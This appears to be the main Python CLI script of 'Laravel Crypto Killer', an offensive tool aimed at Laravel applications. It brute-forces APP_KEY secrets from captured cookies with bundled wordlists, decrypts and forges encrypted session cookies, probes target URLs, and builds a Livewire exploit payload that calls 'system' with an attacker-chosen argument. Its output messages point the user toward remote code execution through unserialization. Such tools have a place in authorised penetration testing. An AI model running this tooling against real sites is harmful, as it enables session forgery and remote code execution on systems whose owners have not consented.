#!/usr/bin/env python3

import argparse
import sys
import base64
import os
import re
import signal
import json
import importlib

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
if SCRIPT_DIR not in sys.path:
    sys.path.insert(0, SCRIPT_DIR)

from tqdm import tqdm
from concurrent.futures import ProcessPoolExecutor
from concurrent.futures import as_completed
from lib.core.laravel_encrypter import LaravelEncrypter
from lib.core.laravel_encrypter import LaravelEncrypterError

"""
Class LaravelCryptoKiller, defines all the CLI logic.
"""
class LaravelCryptoKiller():
    def __init__(self):
        self.laravel_encrypter = None
        self.threads = 10
        self.number_of_hit = 0
        self.number_of_serialized_data = 0
        self.results = []
        self.key_file_path = None
        self.exploits = ["livewire"]

    """
    Function managing interuption
    """
    def signal_handler(self, sig, frame):
        os._exit(1)

    """
    Creates a progress bar to give intel on the probable duration of the bruteforce.
    The bruteforce uses self.threads as the number of threads to use.
    """
    def bruteforce_progress(self, function_to_use, ciphers):
        l = len(ciphers)
        with tqdm(total=l) as pbar:
            with ProcessPoolExecutor(max_workers=self.threads) as executor:
                futures = {executor.submit(function_to_use, cipher): cipher for cipher in ciphers}
                results = {}
                for future in as_completed(futures):
                    cipher = futures[future]
                    results[cipher] = future.result()
                    result = results[cipher]
                    pbar.update(1)
                    if result:
                        result["cipher"] = cipher
                        result["is_serialized_data"] = False
                        self.results.append(result)
                        if self.is_serialized_data(result["value"]):
                            self.number_of_serialized_data += 1
                            result["is_serialized_data"] = True
                        self.number_of_hit += 1

    """
    Takes a cipher and tries to bruteforce APP_KEY used to cipher it
    """
    def bruteforce_cipher(self, cipher):
        directory=os.path.join(SCRIPT_DIR, "wordlists")
        if self.key_file_path:
            with open(self.key_file_path, "r", encoding="utf-8") as key_file:
                result = self.laravel_encrypter.bruteforce_from_file(key_file, cipher)
        else:
            for filename in os.scandir(directory):
                if filename.is_file():
                    with open(filename.path, "r", encoding="utf-8") as file_to_test:
                        result = self.laravel_encrypter.bruteforce_from_file(file_to_test, cipher)
                    if result:
                        to_print = "[+] It is your lucky day! A key was identified!\nCipher : {}\nKey : {}\n[*] Unciphered value\n{}".format(cipher, result["key"], result["value"]).strip()
                        if self.is_serialized_data(result["value"]):
                            to_print = "[+] It is your lucky day! A key was identified!\nCipher : {}\nKey : {}\n[*] Unciphered value\n{}\n[+] Matched serialized data in results!".format(cipher, result["key"], result["value"]).strip()
                        print(to_print)
                        break
        return result
    """
    Checks if the data seems like a PHP serialized string
    """
    def is_serialized_data(self, unciphered_data):
        result = re.search("(i|s|a|o|d|O):(.*);", unciphered_data)
        return result

    
    def main(self):
        usage = r"""
 ___                                _       ___                    _             __       _   _              
(O O)                              (_ )    ( O_`\                 ( )_          ( O)    _(_ )(_ )            
 | |      _ _ _ __  _ _ _   _   __  | |    | ( (_)_ __ _   _ _ _  | ,_)  _      |  |/')(_)| | | |   __  _ __ 
 | |    /'_` ( '__/'_` ( ) ( )/'__`\| |    | |  _( '__( ) ( ( '_`\| |  /'_`\    |  , < | || | | | /'__`( '__)
<  |__ ( (_| | | ( (_| | \_/ (  ___/| |   <  (_( | |  | (_) | (_) | |_( (_) )  <  | \`\| || | | |(  ___| |   
<_____/`\__,_(_) `\__,_`\___/`\____(___)  <_____/(_)  `\__, | ,__/`\__`\___/'  <__)  (_(_(___(___`\____(_)   
                                                     ( )_| | |                                             
                                                     `\___/(_)                                             
        Laravel Crypto Killer works with Laravel encrypted values produced by encrypt(), encryptString(), and encrypted cookies.

        Most commands need the target APP_KEY from .env. Supported key formats:
          base64:<base64 key from Laravel .env>
          <raw 32 byte key>
          <44 char base64 key without base64: prefix>

        Common workflow:
          1. Start with check when you have a URL and a candidate APP_KEY.
          2. If check says "No cookies decrypted", copy a cookie manually and run decrypt.
          3. Use bruteforce only when you have encrypted values but no APP_KEY.
          4. Use encrypt after you already know the APP_KEY and need a Laravel-compatible encrypted value.

        First examples:
          python3 laravel_crypto_killer.py check -u https://target.test -k 'base64:APP_KEY_HERE'
          python3 laravel_crypto_killer.py check -u https://target.test/login -k 'base64:APP_KEY_HERE'
          python3 laravel_crypto_killer.py decrypt -k 'base64:APP_KEY_HERE' -v 'eyJpdiI6...'
          python3 laravel_crypto_killer.py encrypt -k 'base64:APP_KEY_HERE' -v 'SGVsbG8='
          python3 laravel_crypto_killer.py bruteforce -v 'eyJpdiI6...' --key_file keys.txt

        Notes:
          --value for encrypt must be base64-encoded plaintext. Example: echo -n 'hello' | base64
          --value for decrypt/bruteforce must be a Laravel encrypted payload, often starting with eyJpdiI6.
          "No cookies decrypted" does not always mean the key is wrong. See "check --help".
          Use "<subcommand> --help" for mode-specific examples.

        Authors: @_remsio_, @Kainx42
        ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
        """
        epilog = """
Subcommand quick map:
  check       Fetch target cookies, try decrypt with APP_KEY, print decrypted cookies.
  decrypt     Decrypt one Laravel encrypted value using known APP_KEY.
  encrypt     Encrypt base64 input into Laravel payload using known APP_KEY.
  bruteforce  Try candidate APP_KEY values against one or many encrypted values.
  exploit     Build supported exploit payloads, currently livewire.

Typical first runs:
  python3 laravel_crypto_killer.py check -u https://target.test -k 'base64:APP_KEY_HERE'
  python3 laravel_crypto_killer.py check -u https://target.test/login -k 'base64:APP_KEY_HERE'
  python3 laravel_crypto_killer.py decrypt -k 'base64:APP_KEY_HERE' -v 'COOKIE_VALUE_HERE'
"""
        # Parsing command line arguments
        parser = argparse.ArgumentParser(
            description=usage,
            epilog=epilog,
            formatter_class=argparse.RawTextHelpFormatter
        )
        subparsers = parser.add_subparsers(
            title='subcommands',
            description='Pick one mode. Run "python3 laravel_crypto_killer.py <mode> --help" for examples.',
            dest="subparser_name"
        )

        # Exploits options
        parser_exploit = subparsers.add_parser(
            'exploit',
            help="Build a supported exploit payload",
            description="""Build a payload for a supported Laravel attack surface.

Livewire mode expects a captured Livewire request JSON. Pass it as a file path or raw JSON string.""",
            epilog="""Example:
  python3 laravel_crypto_killer.py exploit -e livewire -k 'base64:APP_KEY_HERE' -j request.json --function system -p id
""",
            formatter_class=argparse.RawTextHelpFormatter
        )
        parser_exploit.add_argument('--exploit', '-e', required=True, default="", help="Exploit module to run. Currently supported: livewire", choices=self.exploits)
        parser_exploit.add_argument("--key", "-k", required=True, default="", help="Laravel APP_KEY from .env. Example: base64:...")
        parser_exploit.add_argument("--json", "-j", default="", help="Captured Livewire request JSON. Can be raw JSON or a path to a JSON file.")
        parser_exploit.add_argument("--function", '-f', default="system", help="Function name to call in generated payload. Default: system")
        parser_exploit.add_argument("--param","-p", default="id", help="Argument passed to the function. Default: id")

        # Encrypt options
        parser_encrypt = subparsers.add_parser(
            'encrypt',
            help="Encrypt base64 input into a Laravel encrypted payload",
            description="""Encrypt base64-encoded plaintext into a Laravel-compatible encrypted value.

Important: --value is NOT raw text. Base64-encode it first:
  echo -n 'hello' | base64
""",
            epilog="""Examples:
  python3 laravel_crypto_killer.py encrypt -k 'base64:APP_KEY_HERE' -v 'SGVsbG8='
  python3 laravel_crypto_killer.py encrypt -k 'base64:APP_KEY_HERE' -v '<base64_payload>' -sc '<40_char_session_hash>'
""",
            formatter_class=argparse.RawTextHelpFormatter
        )
        parser_encrypt.add_argument("--key", "-k", default="", help="Laravel APP_KEY from .env. Example: base64:...")
        parser_encrypt.add_argument("--value", "-v", default="", help="Base64-encoded plaintext to encrypt. Example for 'Hello': SGVsbG8=", required=True)
        parser_encrypt.add_argument("--session_cookie", "-sc", default=False, help="Format value for SESSION_DRIVER=cookie. Provide the 40-char hash found before the pipe (|) in decrypted session data.")

        # Decrypt options
        parser_decrypt = subparsers.add_parser(
            'decrypt',
            help="Decrypt one Laravel encrypted value",
            description="""Decrypt one Laravel encrypted payload with a known APP_KEY.

Use this for copied cookies, XSRF-TOKEN values, laravel_session values, or output from Laravel encrypt().""",
            epilog="""Examples:
  python3 laravel_crypto_killer.py decrypt -k 'base64:APP_KEY_HERE' -v 'eyJpdiI6...'
  python3 laravel_crypto_killer.py decrypt -k 'base64:APP_KEY_HERE' -v 'eyJpdiI6IkdhT2lu...%3D'

Where to get --value:
  Browser devtools -> Application/Storage -> Cookies -> copy XSRF-TOKEN or laravel_session.
  Burp/ZAP -> copy Set-Cookie value.
  curl -I https://target.test/login -> copy cookie value after Set-Cookie name=.

Expected Laravel encrypted value:
  Often starts with eyJpdiI6
  May be URL-encoded and end with %3D or %3D%3D
  Usually decodes to JSON containing iv, value, mac, tag
""",
            formatter_class=argparse.RawTextHelpFormatter
        )
        parser_decrypt.add_argument("--key", "-k", default="", help="Laravel APP_KEY from .env. Example: base64:...", required=True)
        parser_decrypt.add_argument("--value", "-v", default="", help="Laravel encrypted payload to decrypt, often starts with eyJpdiI6", required=True)

        # Check options
        parser_check = subparsers.add_parser(
            'check',
            help="Fetch site cookies and test APP_KEY",
            description="""Request a URL, collect response cookies, and try to decrypt each cookie with the supplied APP_KEY.

Good first command when you have a candidate APP_KEY and want to know whether it matches the app.""",
            epilog="""Examples:
  python3 laravel_crypto_killer.py check -u https://target.test -k 'base64:APP_KEY_HERE'
  python3 laravel_crypto_killer.py check -u https://target.test/login -k 'base64:APP_KEY_HERE'
  python3 laravel_crypto_killer.py check -u https://target.test/admin/login -k 'base64:APP_KEY_HERE'
  python3 laravel_crypto_killer.py check -u https://target.test/sanctum/csrf-cookie -k 'base64:APP_KEY_HERE'

If you see "[-] No cookies decrypted.":
  This command only tests cookies returned by that one URL.
  It can fail even with a valid key if the URL returns no encrypted Laravel cookies.
  Try /login, /admin/login, /sanctum/csrf-cookie, or the exact route that sets cookies.
  The cookie may require a browser session, auth, specific Host header, or HTTP instead of HTTPS.
  The key may be wrong, the app may not be Laravel, or the app may not encrypt cookies on that route.

Manual fallback when check is confusing:
  1. Open browser devtools -> Application/Storage -> Cookies.
  2. Copy XSRF-TOKEN or laravel_session value.
  3. Run:
     python3 laravel_crypto_killer.py decrypt -k 'base64:APP_KEY_HERE' -v 'PASTE_COOKIE_VALUE'
""",
            formatter_class=argparse.RawTextHelpFormatter
        )
        parser_check.add_argument("--url", "-u", default="", help="Target URL to request. Example: https://target.test", required=True)
        parser_check.add_argument("--key", "-k", default="", help="Laravel APP_KEY from .env. Example: base64:...", required=True)

        # Bruteforce options
        parser_bruteforce = subparsers.add_parser(
            'bruteforce',
            help="Try candidate APP_KEY values against encrypted data",
            description="""Try candidate APP_KEY values until one decrypts a Laravel encrypted payload.

You need at least one encrypted value from the app. Common sources:
  XSRF-TOKEN cookie
  laravel_session cookie
  Any value returned by Laravel encrypt()/encryptString()

By default, built-in wordlists from ./wordlists are used. Use --key_file for your own candidates.""",
            epilog="""Examples:
  python3 laravel_crypto_killer.py bruteforce -v 'eyJpdiI6...' --key_file keys.txt
  python3 laravel_crypto_killer.py bruteforce --cipher_file ciphers.txt --key_file keys.txt -t 20
""",
            formatter_class=argparse.RawTextHelpFormatter
        )
        parser_bruteforce.add_argument('--key_file', help="Candidate APP_KEY file, one key per line. If omitted, bundled wordlists are used.", required=False)
        parser_bruteforce.add_argument('--cipher_file', help="File of Laravel encrypted payloads to test, one per line.", required=False)
        parser_bruteforce.add_argument("--value", "-v", default="", help="Single Laravel encrypted payload to test, often starts with eyJpdiI6", required=False)
        parser_bruteforce.add_argument("--threads", "-t", type=int, default=10, help="Parallel worker count. Default: 10", required=False)
        parser_bruteforce.add_argument("--result_file", default=os.path.join(SCRIPT_DIR, "results", "results.json"), help="JSON output path. Default: ./results/results.json", required=False)

        # Exploit options
        args = parser.parse_args()
        if args.subparser_name == "exploit":
            exploit_imp = importlib.import_module(f"exploits.{args.exploit}")
            if args.exploit == "livewire":
                if len(args.json) == 0:
                    print(f"[-] Livewire exploit needs a JSON to be exploited, usage:\n{sys.argv[0]} exploit -e livewire -k '{args.key}' -j request.json")
                    sys.exit(1)
                args = (args.json, args.function, args.param, args.key)
                
            exploit_cls = exploit_imp.ExploitEncrypter(*args)
            payload = exploit_cls.run()
            if len(payload) == 0:
                sys.exit(1)
            print(payload)

        if args.subparser_name == "encrypt":
            self.laravel_encrypter = LaravelEncrypter(args.key)
            try:
                if args.session_cookie:
                    print("[+] Here is your laravel ciphered session cookie, happy hacking mate!")
                    print(self.laravel_encrypter.encrypt_session_cookie(args.value, args.session_cookie).decode("ascii"))
                else:
                    print("[+] Here is your laravel ciphered value, happy hacking mate!")
                    print(self.laravel_encrypter.encrypt(args.value).decode("ascii"))
            except LaravelEncrypterError:
                print("[-] Unable to encrypt the data with the given key")
                sys.exit(1)
        elif args.subparser_name == "decrypt":
            self.laravel_encrypter = LaravelEncrypter(args.key)
            try:
                result = self.laravel_encrypter.decrypt(args.value)
            except LaravelEncrypterError as error:
                print("[-] Unable to decrypt the cipher with the given key\n{}".format(error))
                sys.exit(1)
            print("[+] Unciphered value identified!")
            print("[*] Unciphered value")
            print(result.decode("utf-8"))
            print("[*] Base64 encoded unciphered version")
            print(base64.b64encode(result))
            if self.is_serialized_data(result.decode("utf-8")):
                print("[+] Matched serialized data in results! It's time to exploit unserialization to get RCE mate!".format(self.number_of_serialized_data))
            sys.exit(0)
        elif args.subparser_name == "bruteforce":
            signal.signal(signal.SIGINT, self.signal_handler)
            if not args.value and not args.cipher_file:
                 print("[*] You should define the option -v or --file_cipher to use bruteforce mode")
                 sys.exit(1)
            self.laravel_encrypter = LaravelEncrypter()
            # load all ciphers, or only one depending on the options
            ciphers = []
            if args.cipher_file:
                with open(args.cipher_file, "r", encoding="utf-8") as cipher_file:
                    for line in cipher_file:
                        ciphers.append(line.strip())
            else:
                ciphers.append(args.value)

            # By default, we use all the values from the folder wordlists
            if not args.key_file:
                directory = os.path.join(SCRIPT_DIR, "wordlists")
                print("[*] The option --key_file was not defined, using files from the folder {}...".format(directory))
            
            self.number_of_hit = 0
            self.number_of_serialized_data = 0
            self.key_file_path = args.key_file
            self.threads = args.threads
            #Use of multithreading
            self.bruteforce_progress(self.bruteforce_cipher, ciphers)
            if args.cipher_file:
                print("[*] Data loaded from {}".format(args.cipher_file.name))
            print("[*] {} cipher(s) loaded".format(len(ciphers)))
            if self.number_of_hit > 0 or self.number_of_serialized_data > 0:
                print("[+] Found a valid key for {} cipher(s)!".format(self.number_of_hit))
                if self.number_of_serialized_data > 0:
                    print("[+] Matched {} serialized data in results! It's time to exploit unserialization to get RCE mate!".format(self.number_of_serialized_data))
                else:
                    print("[-] No serialization pattern matched, probably no way to unserialize from this :(")
                # Save results into a file
                print("[+] Results saved in the file {}".format(args.result_file))
                command_used = ' '.join(sys.argv)
                with open(args.result_file, 'w', encoding='utf-8') as file_results:
                    stats = {"results": self.results,"command_used": command_used, "number_of_ciphers_loaded": len(ciphers), "number_of_key_cracked": self.number_of_hit, "number_of_serialized_data": self.number_of_serialized_data}
                    json.dump(stats, file_results, ensure_ascii=False, indent=4)
                sys.exit(0)
            print("[-] No key identified during the bruteforce attempt :(")
        elif args.subparser_name == "check":
            from lib.core.checker import checker
            cookies_decrypted = checker(args.url, args.key)
            if cookies_decrypted:
                print("[+] Cookies decrypted:")
                for cookie, value in cookies_decrypted.items():
                    print(f"    * {cookie}")
                    if LaravelCryptoKiller().is_serialized_data(value.decode("utf-8")):
                        print(" (contains serialized data)")
                    print(value.decode("utf-8"))
            else:
                print("[-] No cookies decrypted.")


if __name__ == "__main__":
    laravel_crypto_killer = LaravelCryptoKiller()
    laravel_crypto_killer.main()
    sys.exit(0)
